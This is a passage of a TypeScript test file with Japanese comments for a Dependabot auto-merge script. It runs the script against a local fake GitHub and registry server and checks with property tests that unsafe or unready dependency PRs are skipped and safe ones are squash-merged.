/**
 * test-dependabot-automerge.ts — dependabot-automerge/main.ts を、偽の GitHub とレジストリ (127.0.0.1 の空きポートの 1 つのサーバー) を相手に回し、merge するか・見送りの理由・送った要求を検査する。verify.sh から呼ぶ。
 *
 * 偽のサーバーは main.ts が呼ぶ経路だけを持つ。main.ts は DEPENDABOT_AUTOMERGE_TEST_ORIGIN で `<origin>/<検査の id>/<host>/<path>` へ問い合わせ、サーバーは検査ごとの世界 (World) から応える。応答の形は実物から写した (main.ts の先頭の「外部の契約の出典」)。
 *
 * 検査すること:
 * - 変異の表 (mutations) の全部を、当てはまる ecosystem の全部に 1 つずつ当てる (有限なので列挙する)。期待は下の性質と同じ。
 * - 性質 (fast-check): 条件を全部満たす PR (ecosystem ごとの土台) に、「見送りになる変異」を 0〜3 個と「結果を変えない変異」を重ねる。
 *   - 見送りになる変異が 0 個なら、merge した行が出て、`PUT pulls/<n>/merge` が `{merge_method: "squash", sha: <head>}` でちょうど 1 回届き、exit 0。
 *   - 1 個以上なら、見送りの行が出て、理由の分類 (行頭の `<分類>:`) は 1 つ以上で、全部が重ねた変異の分類のどれか。PUT は、merge の直前まで通る変異 (GitHub が merge を拒む) だけのとき 1 回、他は 0 回。exit 0。
 *   - merge したときだけ、必須の workflow (verify) を `POST actions/workflows/<id>/dispatches` で `{ref: "main", return_run_details: true}` でちょうど 1 回起こす。merge しなければ起こさない。
 *   - どの場合も、GET と上の PUT・POST の他の要求が無く、Authorization は api.github.com にだけ付き、Dependabot のものでない PR の行は出ない。
 * - 例: 性質の生成器に入れていない形 (下の examples)。レジストリや GitHub の 500 は「失敗」の行と exit 1 になり、他の PR は続ける。環境変数の誤りは exit 2。
 *   merge の後の CI: 複数の merge でも base のブランチと名前ごとに 1 回起こす。422 と active な workflow が無いことは「CI が始まっていない」で exit 0、他の失敗は exit 1 で残りの起動を続ける。
 * 時刻は実時刻で、公開日時は「cooldown の境から 2 時間以上離れた」値だけを作る (境ちょうどは検査しない)。
 * mergeable が null の間の 2 秒の待ちは実際に待つ (待つ例は 2 つ)。
 *
 * このスクリプトの入力と環境の定義域:
 * - 引数は取らない。渡されれば理由を出して落ちる。
 * - 読む環境変数: PATH (deno)・TMPDIR (未設定か空なら /tmp)・HOME と DENO_DIR (deno の cache の場所。子の deno に渡す)・AUTOMERGE_RUNS (性質の試行数。既定 30。1〜10000 の整数)・FC_SEED (再現する seed。32 ビットの符号付き整数)。
 * - main.ts の依存 (@std/yaml) が deno の cache に無ければ、子の deno が jsr.io から取る。
 * - 後始末: 一時ディレクトリ (サマリーのファイル) は終わったときに消す。SIGINT・SIGTERM では子に SIGTERM を送り、終わりを待ってから消す。偽のサーバーは自分のプロセスの中にあり、終われば止まる。
 *
 * 並行の検査が共有する、変わりうる状態: 偽のサーバーの世界の表 (検査の id が鍵。検査は自分の id だけを読み書きする) と deno の cache。
 */
import fc from "fast-check";

const self = "test-dependabot-automerge.ts";
const here = decodeURIComponent(new URL("..", import.meta.url).pathname).replace(/\/$/, "");
const dec = new TextDecoder();

if (Deno.args.length) {
  console.error(`${self}: 引数は取らない (${Deno.args.join(" ")})`);
  Deno.exit(1);
}
const intEnv = (name: string, min: number, max: number): number | undefined => {
  const raw = Deno.env.get(name);
  if (raw === undefined) return undefined;
  const n = Number(raw);
  if (!/^-?(0|[1-9][0-9]*)$/.test(raw) || n < min || n > max) {
    console.error(`${self}: ${name} は ${min}〜${max} の整数: ${raw}`);
    Deno.exit(1);
  }
  return n;
};
const numRuns = intEnv("AUTOMERGE_RUNS", 1, 10000) ?? 30;
const seed = intEnv("FC_SEED", -2147483648, 2147483647);

const tmp = await Deno.makeTempDir({ dir: Deno.env.get("TMPDIR") || "/tmp", prefix: "dependabot-automerge-test." });
const cleanup = () => {
  try {
    Deno.removeSync(tmp, { recursive: true });
  } catch (e) {
    if (!(e instanceof Deno.errors.NotFound)) throw e;
  }
};
addEventListener("unload", cleanup);
addEventListener("unhandledrejection", cleanup);
const children = new Set<Deno.ChildProcess>();
let interrupted = false;
const interrupt = async (code: number) => {
  if (interrupted) return;
  interrupted = true;
  for (const c of children) {
    try {
      c.kill("SIGTERM");
    } catch (e) {
      // 既に終わっている
      if (!(e instanceof TypeError || e instanceof Deno.errors.NotFound)) throw e;
    }
  }
  await Promise.allSettled([...children].map((c) => c.status));
  Deno.exit(code);
};
Deno.addSignalListener("SIGINT", () => interrupt(130));
Deno.addSignalListener("SIGTERM", () => interrupt(143));

// ---- 世界 ----

const REPO = "o/r";
const TOKEN = "test-token";
const BOT = "dependabot[bot]";
const HOUR = 3_600_000;
const now = Date.now();
const iso = (ms: number) => new Date(ms).toISOString();

type Kind = "npm" | "bun" | "uv" | "pip" | "deno-npm" | "deno-jsr" | "actions" | "docker" | "compose";
type Registry = "npm" | "pypi" | "jsr" | "actions" | "docker";
const registryOf: Record<Kind, Registry> = { npm: "npm", bun: "npm", uv: "pypi", pip: "pypi", "deno-npm": "npm", "deno-jsr": "jsr", actions: "actions", docker: "docker", compose: "docker" };

interface Ver {
  version: string;
  /** 公開日時 (ms)。 */
  at: number;
  /** yanked (pypi・jsr)・prerelease の印 (actions)。 */
  inactive?: boolean;
}
interface Pr {
  kind: Kind;
  number: number;
  ref: string;
  /** base のブランチ。 */
  base: string;
  sha: string;
  draft: boolean;
  labels: string[];
  login: string;
  userType: string;
  headRepo: string;
  commits: { sha: string; author: string; committer: string; verified: boolean; message: string }[];
  files: { filename: string; status: string; patch?: string }[];
  checkRuns: { name: string; status: string; conclusion: string | null }[];
  statuses: { context: string; state: string }[];
  workflowRuns: { name: string; status: string; conclusion: string | null }[];
  /** `GET pulls/<n>` が順に返す mergeable。最後の値を繰り返す。 */
  mergeable: (boolean | null)[];
  /** `PUT pulls/<n>/merge` の応答。 */
  mergeStatus: number;
  dep: { name: string; version: string };
  /** レジストリの版。 */
  versions: Ver[];
  /** レジストリが依存の名前に返す status (200 なら versions から作った本文)。 */
  registryStatus: number;
  /** `GET pulls/<n>` (merge の直前の読み直し) だけが返す、一覧の後に変わった値。 */
  fresh?: { draft?: boolean; labels?: string[]; state?: string; sha?: string };
  /** `GET commits/tags/<tag>` が返す sha を版ごとに変える。無い版は、対象の版なら 2 の並び、他の版なら 1 の並び。 */
  tagShas?: Record<string, string>;
  /** docker の tag の一覧を古い順に返す (実物は新しい順)。 */
  oldestFirst?: boolean;
}
interface Req {
  method: string;
  host: string;
  path: string;
  auth: string | null;
  body: string;
}
/** `GET actions/workflows` の 1 件。dispatch は `POST …/dispatches` の status。 */
interface Workflow {
  id: number;
  name: string;
  state: string;
  dispatch: number;
}
interface World {
  prs: Pr[];
  workflows: Workflow[];
  /** `GET actions/workflows` の status (200 なら workflows)。 */
  workflowsStatus: number;
  log: Req[];
  /** `GET pulls/<n>` を受けた回数。 */
  polls: Map<number, number>;
}
const worlds = new Map<string, World>();

const message = (deps: { name: string; version: string; type?: string }[]) =>
  `build(deps): bump\n\nBumps things.\n\n---\nupdated-dependencies:\n${
    deps.map((d) => `- dependency-name: ${JSON.stringify(d.name)}\n  dependency-version: ${d.version}\n  dependency-type: direct:production\n${d.type === undefined ? "" : `  update-type: ${d.type}\n`}`).join("")
  }...\n\nSigned-off-by: dependabot[bot] <support@github.com>`;

const patch = (removed: string, added: string) => `@@ -3,3 +3,3 @@\n context\n-${removed}\n+${added}\n context`;
const digest = "a".repeat(64);
const uvLock = (number: number) => `@@ -3,5 +3,5 @@\n [[package]]\n name = "py-pkg${number}"\n-version = "1.4.1"\n+version = "1.4.2"\n source = { registry = "https://pypi.org/simple" }`;

/** 条件を全部満たす PR。cool は cooldown の日数。 */
function basePr(kind: Kind, number: number, cool: number): Pr {
  const old = now - cool * 24 * HOUR - 2 * HOUR, recent = now - cool * 24 * HOUR + 2 * HOUR;
  const sha = number.toString(16).padStart(40, "0");
  const by: Record<Kind, { eco: string; name: string; files: Pr["files"] }> = {
    npm: {
      eco: "npm_and_yarn",
      name: `@scope/pkg${number}`,
      files: [{ filename: "package.json", status: "modified", patch: patch(`"@scope/pkg${number}": "^1.4.1"`, `"@scope/pkg${number}": "^1.4.2"`) }, { filename: "web/package-lock.json", status: "modified", patch: `@@ -5,7 +5,7 @@\n     },\n     "node_modules/@scope/pkg${number}": {\n-      "version": "1.4.1",\n+      "version": "1.4.2",\n       "dev": true,` }],
    },
    bun: { eco: "bun", name: `pkg${number}`, files: [{ filename: "package.json", status: "modified", patch: patch("a", "b") }, { filename: "bun.lock", status: "modified", patch: patch(`    "pkg${number}": ["pkg${number}@1.4.1", "", {}, "sha512-a"],`, `    "pkg${number}": ["pkg${number}@1.4.2", "", {}, "sha512-b"],`) }] },
    // lock だけが変わる更新: 名前は差分の文脈の行にあり、lock の綴り (PEP 503 で正規化したもの) は commit message の名前と違う。
    uv: { eco: "uv", name: `Py_Pkg${number}`, files: [{ filename: "core/uv.lock", status: "modified", patch: uvLock(number) }] },
    pip: { eco: "pip", name: `pkg${number}`, files: [{ filename: "requirements-dev.txt", status: "modified", patch: patch(`pkg${number}==1.4.1`, `pkg${number}[extra] == 1.4.2 ; python_version >= "3.12"`) }] },
    "deno-npm": {
      eco: "deno",
      name: `@scope/pkg${number}`,
      files: [{ filename: "deno.json", status: "modified", patch: patch(`"x": "npm:@scope/pkg${number}@1.4.1"`, `"x": "npm:@scope/pkg${number}@1.4.2"`) }, { filename: "deno.lock", status: "modified", patch: patch("a", "b") }],
    },
    // 範囲で書くリポ: 固定する版は deno.lock の specifiers の値。
    "deno-jsr": {
      eco: "deno",
      name: `@std/pkg${number}`,
      files: [{ filename: "deno.jsonc", status: "modified", patch: patch(`"x": "jsr:@std/pkg${number}@^1.4.1"`, `"x": "jsr:@std/pkg${number}@^1.4.2"`) }, { filename: "deno.lock", status: "modified", patch: patch(`    "jsr:@std/pkg${number}@^1.4.1": "1.4.1",`, `    "jsr:@std/pkg${number}@^1.4.2": "1.4.2",`) }],
    },
    actions: {
      eco: "github_actions",
      name: `owner/action${number}`,
      files: [{ filename: ".github/workflows/check.yml", status: "modified", patch: patch(`      - uses: owner/action${number}@${"1".repeat(40)} # v1.4.1`, `      - uses: owner/action${number}@${"2".repeat(40)} # v1.4.2`) }],
    },
    docker: { eco: "docker", name: `img${number}`, files: [{ filename: "core/Dockerfile", status: "modified", patch: patch("FROM x", `FROM img${number}:1.4.2-trixie@sha256:${digest} AS base`) }] },
    compose: { eco: "docker_compose", name: `ns/img${number}`, files: [{ filename: "e2e/docker-compose.yml", status: "modified", patch: patch("    image: x", `    image: "docker.io/ns/img${number}:1.4.2-trixie"`) }] },
  };
  const { eco, name, files } = by[kind];
  const registry = registryOf[kind];
  const suffix = registry === "docker" ? "-trixie" : "";
  const version = `1.4.2${suffix}`;
  // 対象の他は、どれも数えない版: 古い版、別の major の新しい版、prerelease の新しい版、取り下げ・prerelease の印のある新しい版 (docker は別の残りの新しい版と数字でない tag)。
  const versions: Ver[] = [
    { version: `1.4.1${suffix}`, at: old - 240 * HOUR },
    { version, at: old },
    { version: `2.0.0${suffix}`, at: recent },
  ];
  if (registry === "docker") versions.push({ version: "1.5.0-bookworm", at: recent }, { version: "latest", at: recent + HOUR });
  else versions.push({ version: registry === "pypi" ? "1.5.0rc1" : "1.5.0-beta.1", at: recent });
  if (registry !== "docker" && registry !== "npm") versions.push({ version: "1.4.3", at: recent, inactive: true });
  return {
    kind,
    number,
    ref: `dependabot/${eco}/${name.replace("@", "")}-${version}`,
    base: "main",
    sha,
    draft: false,
    labels: ["dependencies"],
    login: BOT,
    userType: "Bot",
    headRepo: REPO,
    commits: [{ sha, author: BOT, committer: "web-flow", verified: true, message: message([{ name, version, type: "version-update:semver-patch" }]) }],
    files,
    checkRuns: [{ name: "verify", status: "completed", conclusion: "success" }],
    statuses: [],
    workflowRuns: [{ name: "verify", status: "completed", conclusion: "success" }],
    mergeable: [true],
    mergeStatus: 200,
    dep: { name, version },
    versions,
    registryStatus: 200,
  };
}

// ---- 偽のサーバー ----

const json = (body: unknown, status = 200) => new Response(JSON.stringify(body), { status, headers: { "content-type": "application/json" } });
const notFound = () => json({ message: "Not Found" }, 404);

function page<T>(items: T[], q: URLSearchParams, sizeKey = "per_page"): T[] {
  const size = Number(q.get(sizeKey)), n = Number(q.get("page"));
  if (!(size > 0 && n > 0)) throw new Error(`ページの指定が無い: ${q}`);
  return items.slice((n - 1) * size, n * size);
}

function registryBody(pr: Pr): unknown {
  const vs = pr.versions;
  switch (registryOf[pr.kind]) {
    case "npm":
      return { name: pr.dep.name, versions: Object.fromEntries(vs.map((v) => [v.version, {}])), time: { created: iso(0), modified: iso(now), ...Object.fromEntries(vs.map((v) => [v.version, iso(v.at)])) } };
    case "pypi":
      return { info: {}, releases: Object.fromEntries(vs.map((v) => [v.version, [{ upload_time_iso_8601: iso(v.at - HOUR), yanked: !!v.inactive }, { upload_time_iso_8601: iso(v.at), yanked: !!v.inactive }]])) };
    case "jsr":
      return { latest: pr.dep.version, versions: Object.fromEntries(vs.map((v) => [v.version, { createdAt: iso(v.at), ...(v.inactive ? { yanked: true } : {}) }])) };
    case "actions":
      return [{ tag_name: "v9.9.9", draft: true, prerelease: false, published_at: null }, ...vs.map((v) => ({ tag_name: `v${v.version}`, draft: false, prerelease: !!v.inactive, published_at: iso(v.at) }))];
    case "docker":
      return vs.map((v) => ({ name: v.version, last_updated: iso(v.at), tag_last_pushed: iso(v.at) })).sort((a, b) => (pr.oldestFirst ? -1 : 1) * b.last_updated.localeCompare(a.last_updated));
  }
}

function respond(w: World, method: string, host: string, path: string, q: URLSearchParams): Response {
  const m = (re: RegExp) => re.exec(path);
  const forRegistry = (registry: Registry, name: string) => w.prs.find((p) => registryOf[p.kind] === registry && p.dep.name === name);
  const served = (pr: Pr | undefined, body: (pr: Pr) => unknown): Response => !pr ? notFound() : pr.registryStatus === 200 ? json(body(pr)) : json({ message: "x" }, pr.registryStatus);
  let g: RegExpExecArray | null;
  if (host === "api.github.com") {
    const pr = (n: string) => w.prs.find((p) => p.number === Number(n));
    const bySha = (sha: string) => w.prs.find((p) => p.sha === sha);
    if (path === `/repos/${REPO}/pulls` && method === "GET" && q.get("state") === "open") {
      return json(page(w.prs, q).map((p) => ({ number: p.number, draft: p.draft, labels: p.labels.map((name) => ({ name })), user: { login: p.login, type: p.userType }, head: { sha: p.sha, ref: p.ref, repo: { full_name: p.headRepo } }, base: { ref: p.base } })));
    }
    if ((g = m(/^\/repos\/o\/r\/pulls\/(\d+)\/commits$/)) && method === "GET") {
      return json(page(pr(g[1])!.commits, q).map((c) => ({ sha: c.sha, author: { login: c.author }, committer: { login: c.committer }, commit: { message: c.message, verification: { verified: c.verified } } })));
    }
    if ((g = m(/^\/repos\/o\/r\/pulls\/(\d+)\/files$/)) && method === "GET") return json(page(pr(g[1])!.files, q));
    if ((g = m(/^\/repos\/o\/r\/pulls\/(\d+)$/)) && method === "GET") {
      const p = pr(g[1])!, i = w.polls.get(p.number) ?? 0;
      w.polls.set(p.number, i + 1);
      return json({ number: p.number, state: p.fresh?.state ?? "open", draft: p.fresh?.draft ?? p.draft, labels: (p.fresh?.labels ?? p.labels).map((name) => ({ name })), head: { sha: p.fresh?.sha ?? p.sha }, base: { ref: p.base }, mergeable: p.mergeable[Math.min(i, p.mergeable.length - 1)] });
    }
    if ((g = m(/^\/repos\/o\/r\/pulls\/(\d+)\/merge$/)) && method === "PUT") {
      const p = pr(g[1])!;
      return p.mergeStatus === 200 ? json({ sha: "f".repeat(40), merged: true, message: "Pull Request successfully merged" }) : json({ message: "refused" }, p.mergeStatus);
    }
    if ((g = m(/^\/repos\/o\/r\/commits\/([0-9a-f]{40})\/check-runs$/)) && method === "GET" && q.get("filter") === "latest") {
      const all = bySha(g[1])!.checkRuns;
      return json({ total_count: all.length, check_runs: page(all, q) });
    }
    if ((g = m(/^\/repos\/o\/r\/commits\/([0-9a-f]{40})\/status$/)) && method === "GET") {
      const all = bySha(g[1])!.statuses;
      return json({ state: "x", total_count: all.length, statuses: page(all, q) });
    }
    if (path === `/repos/${REPO}/actions/runs` && method === "GET") {
      const all = bySha(q.get("head_sha") ?? "")!.workflowRuns;
      return json({ total_count: all.length, workflow_runs: page(all, q) });
    }
    if (path === `/repos/${REPO}/actions/workflows` && method === "GET") {
      if (w.workflowsStatus !== 200) return json({ message: "x" }, w.workflowsStatus);
      return json({ total_count: w.workflows.length, workflows: page(w.workflows.map(({ id, name, state }) => ({ id, name, state, path: `.github/workflows/w${id}.yml` })), q) });
    }
    if ((g = m(/^\/repos\/o\/r\/actions\/workflows\/(\d+)\/dispatches$/)) && method === "POST") {
      const wf = w.workflows.find((x) => x.id === Number(g![1]));
      if (!wf) return notFound();
      if (wf.dispatch === 200) return json({ workflow_run_id: 9000 + wf.id, run_url: `https://api.github.com/repos/${REPO}/actions/runs/${9000 + wf.id}`, html_url: `https://github.com/${REPO}/actions/runs/${9000 + wf.id}` });
      if (wf.dispatch === 204) return new Response(null, { status: 204 });
      if (wf.dispatch === 422) return json({ message: "Workflow does not have 'workflow_dispatch' trigger", status: "422" }, 422);
      return json({ message: "x" }, wf.dispatch);
    }
    if ((g = m(/^\/repos\/([^/]+\/[^/]+)\/releases$/)) && method === "GET") return served(forRegistry("actions", g[1]), (p) => page(registryBody(p) as unknown[], q));
    if ((g = m(/^\/repos\/([^/]+\/[^/]+)\/commits\/tags\/v([^/]+)$/)) && method === "GET") {
      const p = forRegistry("actions", g[1]), v = g[2];
      if (!p?.versions.some((x) => x.version === v)) return json({ message: `No commit found for SHA: tags/v${v}` }, 422);
      return json({ sha: p.tagShas?.[v] ?? (v === p.dep.version ? "2" : "1").repeat(40) });
    }
  } else if (method !== "GET") {
    // レジストリには GET しか送らない
  } else if (host === "registry.npmjs.org") {
    return served(forRegistry("npm", decodeURIComponent(path.slice(1))), registryBody);
  } else if (host === "pypi.org" && (g = m(/^\/pypi\/([^/]+)\/json$/))) {
    const name = g[1];
    return served(w.prs.find((p) => registryOf[p.kind] === "pypi" && p.dep.name.toLowerCase().replace(/[-_.]+/g, "-") === name), registryBody);
  } else if (host === "jsr.io" && (g = m(/^\/(@[^/]+\/[^/]+)\/meta\.json$/))) {
    return served(forRegistry("jsr", g[1]), registryBody);
  } else if (host === "hub.docker.com" && (g = m(/^\/v2\/namespaces\/([^/]+)\/repositories\/([^/]+)\/tags(?:\/([^/]+))?$/))) {
    const [, ns, repo, tag] = g;
    const p = forRegistry("docker", ns === "library" ? repo : `${ns}/${repo}`);
    if (!p || p.registryStatus !== 200) return served(p, registryBody);
    const tags = registryBody(p) as { name: string }[];
    if (tag === undefined) return json({ count: tags.length, results: page(tags, q, "page_size") });
    const found = tags.find((t) => t.name === tag);
    return found ? json(found) : notFound();
  }
  return json({ message: `fake: 経路が無い: ${method} ${host}${path}` }, 501);
}

const server = Deno.serve({ hostname: "127.0.0.1", port: 0, onListen: () => {} }, async (req) => {
  const url = new URL(req.url);
  const [, id, host, ...rest] = url.pathname.split("/");
  const w = worlds.get(id);
  if (!w) return json({ message: "fake: 世界が無い" }, 501);
  const path = `/${rest.join("/")}`;
  w.log.push({ method: req.method, host, path, auth: req.headers.get("authorization"), body: await req.text() });
  return respond(w, req.method, host, path, url.searchParams);
});
const origin = `http://127.0.0.1:${server.addr.port}`;

// ---- main.ts を回す ----

interface Result {
  code: number;
  summary: string;
  stderr: string;
  world: World;
}
let nextId = 0;
/** 同時に動かす main.ts の数の上限。 */
const limit = Math.max(1, navigator.hardwareConcurrency);
let active = 0;
const waiters: (() => void)[] = [];
const passEnv = Object.fromEntries(["PATH", "HOME", "DENO_DIR"].flatMap((k) => Deno.env.has(k) ? [[k, Deno.env.get(k)!]] : []));

interface Opts {
  cool?: number;
  required?: string;
  exclude?: string;
  env?: Record<string, string | undefined>;
  /** 既定は active な verify の 1 件 (id 1、起動は 200)。 */
  workflows?: Workflow[];
  workflowsStatus?: number;
}
async function run(prs: Pr[], opts: Opts = {}): Promise<Result> {
  while (active >= limit) await new Promise<void>((r) => waiters.push(r));
  active++;
  try {
    return await spawn(prs, opts);
  } finally {
    active--;
    waiters.shift()?.();
  }
}

async function spawn(prs: Pr[], opts: Opts): Promise<Result> {
  if (interrupted) throw new Error("中断した");
  const id = `w${nextId++}`;
  const world: World = { prs, workflows: opts.workflows ?? [{ id: 1, name: "verify", state: "active", dispatch: 200 }], workflowsStatus: opts.workflowsStatus ?? 200, log: [], polls: new Map() };
  worlds.set(id, world);
  const summaryPath = `${tmp}/${id}.md`;
  const env: Record<string, string | undefined> = {
    ...passEnv,
    GITHUB_REPOSITORY: REPO,
    GITHUB_TOKEN: TOKEN,
    GITHUB_STEP_SUMMARY: summaryPath,
    AUTOMERGE_REQUIRED_WORKFLOWS: opts.required ?? "verify\n",
    AUTOMERGE_COOLDOWN_DAYS: String(opts.cool ?? 7),
    AUTOMERGE_EXCLUDE: opts.exclude ?? "",
    DEPENDABOT_AUTOMERGE_TEST_ORIGIN: `${origin}/${id}`,
    ...opts.env,
  };
  const child = new Deno.Command("deno", {
    args: [
      "run",
      "--frozen",
      "--no-prompt",
      `--allow-net=127.0.0.1:${server.addr.port}`,
      "--allow-env=GITHUB_REPOSITORY,GITHUB_TOKEN,GITHUB_STEP_SUMMARY,AUTOMERGE_REQUIRED_WORKFLOWS,AUTOMERGE_COOLDOWN_DAYS,AUTOMERGE_EXCLUDE,DEPENDABOT_AUTOMERGE_TEST_ORIGIN",
      `--allow-read=${summaryPath}`,
      `--allow-write=${summaryPath}`,
      `${here}/dependabot-automerge/main.ts`,
    ],
    env: Object.fromEntries(Object.entries(env).filter((e): e is [string, string] => e[1] !== undefined)),
    clearEnv: true,
    stdin: "null",
    stdout: "piped",
    stderr: "piped",
  }).spawn();
  children.add(child);
  const out = await child.output().finally(() => children.delete(child));
  worlds.delete(id);
  let summary = "";
  try {
    summary = await Deno.readTextFile(summaryPath);
  } catch (e) {
    if (!(e instanceof Deno.errors.NotFound)) throw e;
  }
  return { code: out.code, summary, stderr: dec.decode(out.stderr), world };
}

/** サマリーの中の PR の行と、その下の理由の分類。 */
function outcome(summary: string, number: number): { line: string; codes: string[] } | undefined {
  const ls = summary.split("\n");
  const i = ls.findIndex((l) => l.startsWith(`- #${number} `));
  if (i < 0) return undefined;
  const codes: string[] = [];
  for (let j = i + 1; j < ls.length && ls[j].startsWith("  - "); j++) codes.push(ls[j].slice(4).split(":")[0]);
  return { line: ls[i], codes };
}
const puts = (w: World) => w.log.filter((r) => r.method === "PUT");
const dispatches = (w: World) => w.log.filter((r) => r.method === "POST");
/** 起動の要求の、workflow の id とブランチ。 */
const dispatched = (w: World) => dispatches(w).map((r) => `${r.path.split("/")[6]}@${JSON.parse(r.body).ref}`).sort();

/** どの検査でも成り立つこと。破れていれば理由。 */
function invariants(r: Result): string | undefined {
  for (const q of r.world.log) {
    const allowed = q.method === "GET" || q.host === "api.github.com" && (q.method === "PUT" && /^\/repos\/o\/r\/pulls\/\d+\/merge$/.test(q.path) || q.method === "POST" && /^\/repos\/o\/r\/actions\/workflows\/\d+\/dispatches$/.test(q.path));
    if (!allowed) return `GET と merge の PUT と起動の POST の他の要求: ${q.method} ${q.host}${q.path}`;
    if (q.method === "POST" && JSON.parse(q.body).return_run_details !== true) return `起動の本文に return_run_details が無い: ${q.body}`;
    const want = q.host === "api.github.com" ? `Bearer ${TOKEN}` : null;
    if (q.auth !== want) return `Authorization が ${q.host} に ${q.auth}`;
  }
  if (/fake: /.test(r.summary)) return "偽のサーバーに無い経路を呼んだ";
  return undefined;
}

// ---- 性質 ----

interface Mutation {
  /** 見送りの理由の分類。 */
  codes: string[];
  /** merge の直前まで通る変異。"conflict" は読み直しで見送り (PUT は出ない)、"refused" は PUT を GitHub が拒む。 */
  late?: "conflict" | "refused";
  only?: Kind[];
  apply(pr: Pr, cool: number): void;
}
const recentOf = (cool: number) => now - cool * 24 * HOUR + 3 * HOUR;
const target = (pr: Pr) => pr.versions.find((v) => v.version === pr.dep.version);
/** 対象の版を書き換える。missingTarget が先に当たって版が無ければ何もしない (変異は生成された順に重ねる)。 */
const onTarget = (pr: Pr, change: (v: NonNullable<ReturnType<typeof target>>) => void) => {
  const v = target(pr);
  if (v) change(v);
};
const suffixOf = (pr: Pr) => registryOf[pr.kind] === "docker" ? "-trixie" : "";
const mutations: Record<string, Mutation> = {
  draft: { codes: ["draft"], apply: (p) => p.draft = true },
  label: { codes: ["label"], apply: (p) => p.labels.push("no-automerge") },
  fork: { codes: ["fork"], apply: (p) => p.headRepo = "someone/r" },
  extraCommit: { codes: ["commits"], apply: (p) => p.commits.unshift({ ...p.commits[0], sha: "e".repeat(40) }) },
  humanAuthor: { codes: ["commits"], apply: (p) => p.commits.at(-1)!.author = "alice" },
  humanCommitter: { codes: ["commits"], apply: (p) => p.commits.at(-1)!.committer = "alice" },
  unverified: { codes: ["commits"], apply: (p) => p.commits.at(-1)!.verified = false },
  staleCommit: { codes: ["commits"], apply: (p) => p.commits.at(-1)!.sha = "d".repeat(40) },
  noMetadata: { codes: ["metadata"], apply: (p) => p.commits.forEach((c) => c.message = "build(deps): bump\n\nSigned-off-by: x") },
  major: { codes: ["update-type"], apply: (p) => p.commits.forEach((c) => c.message = message([{ ...p.dep, type: "version-update:semver-major" }])) },
  noUpdateType: { codes: ["update-type"], apply: (p) => p.commits.forEach((c) => c.message = message([{ ...p.dep }])) },
  extraFile: { codes: ["files"], apply: (p) => p.files.push({ filename: "src/index.ts", status: "modified", patch: patch("a", "b") }) },
  addedFile: { codes: ["files"], apply: (p) => p.files[0].status = "added" },
  noPatch: { codes: ["files"], apply: (p) => delete p.files.at(-1)!.patch },
  // Dependabot が PR を作り直した後、commit message の YAML に古い版 (cooldown を過ぎたもの) が残った形。差分が固定するのは対象の版のまま。
  staleMessage: { codes: ["diff"], apply: (p) => p.commits.forEach((c) => c.message = message([{ name: p.dep.name, version: `1.4.1${suffixOf(p)}`, type: "version-update:semver-patch" }])) },
  noPin: { codes: ["diff", "files"], apply: (p) => p.files.forEach((f) => f.patch = patch("a", "b")) },
  secondPin: {
    codes: ["diff"],
    only: ["npm", "pip", "deno-npm", "deno-jsr", "docker", "compose"],
    apply: (p) => {
      const n = p.dep.name;
      p.files[0].patch += "\n+" + { npm: `"${n}": "1.4.3"`, pip: `${n}==1.4.3`, "deno-npm": `"y": "npm:${n}@1.4.3"`, "deno-jsr": `"y": "jsr:${n}@1.4.3"`, docker: `FROM ${n}:1.4.3-trixie`, compose: `    image: ${n}:1.4.3-trixie` }[p.kind as "npm"];
    },
  },
  wrongSha: { codes: ["diff"], only: ["actions"], apply: (p) => p.files[0].patch = p.files[0].patch!.replace("2".repeat(40), "3".repeat(40)) },
  movedTag: { codes: ["diff"], only: ["actions"], apply: (p) => p.tagShas = { [p.dep.version]: "4".repeat(40) } },
  strayUses: { codes: ["diff"], only: ["actions"], apply: (p) => p.files[0].patch += `\n+      - uses: other/action@${"2".repeat(40)} # v1.4.2` },
  localUses: { codes: ["diff"], only: ["actions"], apply: (p) => p.files[0].patch += "\n+      - uses: ./.github/actions/x" },
  otherEcosystem: { codes: ["ecosystem"], apply: (p) => p.ref = p.ref.replace(/^dependabot\/[^/]+/, "dependabot/maven") },
  otherPrefix: { codes: ["ecosystem"], apply: (p) => p.ref = p.ref.replace(/^dependabot/, "deps") },
  noChecks: { codes: ["checks"], apply: (p) => p.checkRuns = [] },
  failedCheck: { codes: ["checks"], apply: (p) => p.checkRuns.push({ name: "lint", status: "completed", conclusion: "failure" }) },
  runningCheck: { codes: ["checks"], apply: (p) => p.checkRuns.push({ name: "slow", status: "in_progress", conclusion: null }) },
  cancelledCheck: { codes: ["checks"], apply: (p) => p.checkRuns.push({ name: "c", status: "completed", conclusion: "cancelled" }) },
  failedStatus: { codes: ["checks"], apply: (p) => p.statuses.push({ context: "ci/ext", state: "failure" }) },
  pendingStatus: { codes: ["checks"], apply: (p) => p.statuses.push({ context: "ci/ext", state: "pending" }) },
  noRequired: { codes: ["required"], apply: (p) => p.workflowRuns = p.workflowRuns.map((w) => ({ ...w, name: "other" })) },
  failedRequired: { codes: ["required"], apply: (p) => p.workflowRuns.push({ name: "verify", status: "completed", conclusion: "failure" }) },
  runningRequired: { codes: ["required"], apply: (p) => p.workflowRuns.push({ name: "verify", status: "queued", conclusion: null }) },
  tooNew: { codes: ["cooldown"], apply: (p, cool) => onTarget(p, (v) => v.at = recentOf(cool)) },
  newerPatch: { codes: ["newer"], apply: (p, cool) => p.versions.push({ version: `1.4.10${suffixOf(p)}`, at: recentOf(cool) }) },
  newerMinor: { codes: ["newer"], apply: (p, cool) => p.versions.push({ version: `1.5.0${suffixOf(p)}`, at: recentOf(cool) + HOUR }) },
  newerPost: { codes: ["newer"], only: ["uv", "pip"], apply: (p, cool) => p.versions.push({ version: "1.4.2.post1", at: recentOf(cool) }) },
  missingTarget: { codes: ["registry"], apply: (p) => p.versions = p.versions.filter((v) => v !== target(p)) },
  inactiveTarget: { codes: ["registry"], only: ["uv", "pip", "deno-jsr", "actions"], apply: (p) => onTarget(p, (v) => v.inactive = true) },
  registry404: { codes: ["registry"], apply: (p) => p.registryStatus = 404 },
  registry301: { codes: ["registry"], apply: (p) => p.registryStatus = 301 },
  ghcr: { codes: ["registry"], only: ["docker", "compose"], apply: (p) => p.files[0].patch += `\n+FROM ghcr.io/${p.dep.name}:${p.dep.version}` },
  noImageRef: { codes: ["diff"], only: ["docker", "compose"], apply: (p) => p.files[0].patch = patch("ARG V=1", "ARG V=2") },
  noSpecifier: { codes: ["diff"], only: ["deno-npm", "deno-jsr"], apply: (p) => p.files.forEach((f) => f.patch = patch('"a": 1', '"a": 2')) },
